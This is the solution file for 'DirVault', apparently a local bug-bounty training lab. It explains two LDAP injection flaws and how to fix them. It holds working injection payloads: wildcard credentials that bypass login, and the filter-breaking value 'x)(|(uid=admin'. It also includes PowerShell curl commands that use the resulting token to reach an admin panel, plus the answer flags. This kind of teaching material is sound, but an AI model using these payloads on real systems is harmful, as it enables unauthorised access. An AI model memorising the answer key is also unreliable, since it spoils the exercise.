# DirVault — Solution

> Locked until every bug is found (or you give up). Unlock with
> `bountylab solution dirvault`.

Start with `bountylab start dirvault` and open `http://127.0.0.1:18100`.
Known accounts: `alice / Alice#2026`, `bob / Bob#2026`.

---

## 1. `ldap-login-bypass` (critical, CWE-90, 500 points)

**Root cause:** `(&(uid=${username})(userPassword=${password}))` is built by
string concatenation, so LDAP wildcards and groups work.

```powershell
@'
{"username":"*","password":"*"}
'@ | Set-Content -Encoding ascii l.json
$login = curl.exe -s -X POST http://127.0.0.1:18100/api/login -H "Content-Type: application/json" --data-binary "@l.json" | ConvertFrom-Json
$login
curl.exe -s http://127.0.0.1:18100/api/admin/panel -H "Authorization: Bearer $($login.token)"
```

`(&(uid=*)(userPassword=*))` matches the first entry, the admin:

```
FLAG(ld4p_l0g1n_byp4ss_w1th_4_f1lt3r)
```

**Fix:** escape the LDAP special characters in values (`\2a`, `\28`, `\29`,
`\5c`) or use a library that builds filters from parameters.

---

## 2. `ldap-search-injection` (high, CWE-90, 400 points)

**Root cause:** `(&(objectClass=*)(uid=*${q}*))` - your text can close the
group and add a filter that matches everyone (including the admin's
`description`).

```powershell
curl.exe -s "http://127.0.0.1:18100/api/people?q=*" | Select-Object -First 1
```

(An empty `q` also returns everyone; `*` makes it explicit. If the app ever
filters the response, inject `x)(|(uid=admin` to force the admin entry.)

The admin's description contains:

```
FLAG(ld4p_s34rch_w1ldc4rd_l34ks_4ttr1but3s)
```

**Fix:** escape the input, and never return attributes the caller may not
read (`description` holds secrets here).

---

## Flags

Submit with `bountylab submit dirvault "<flag>"`.
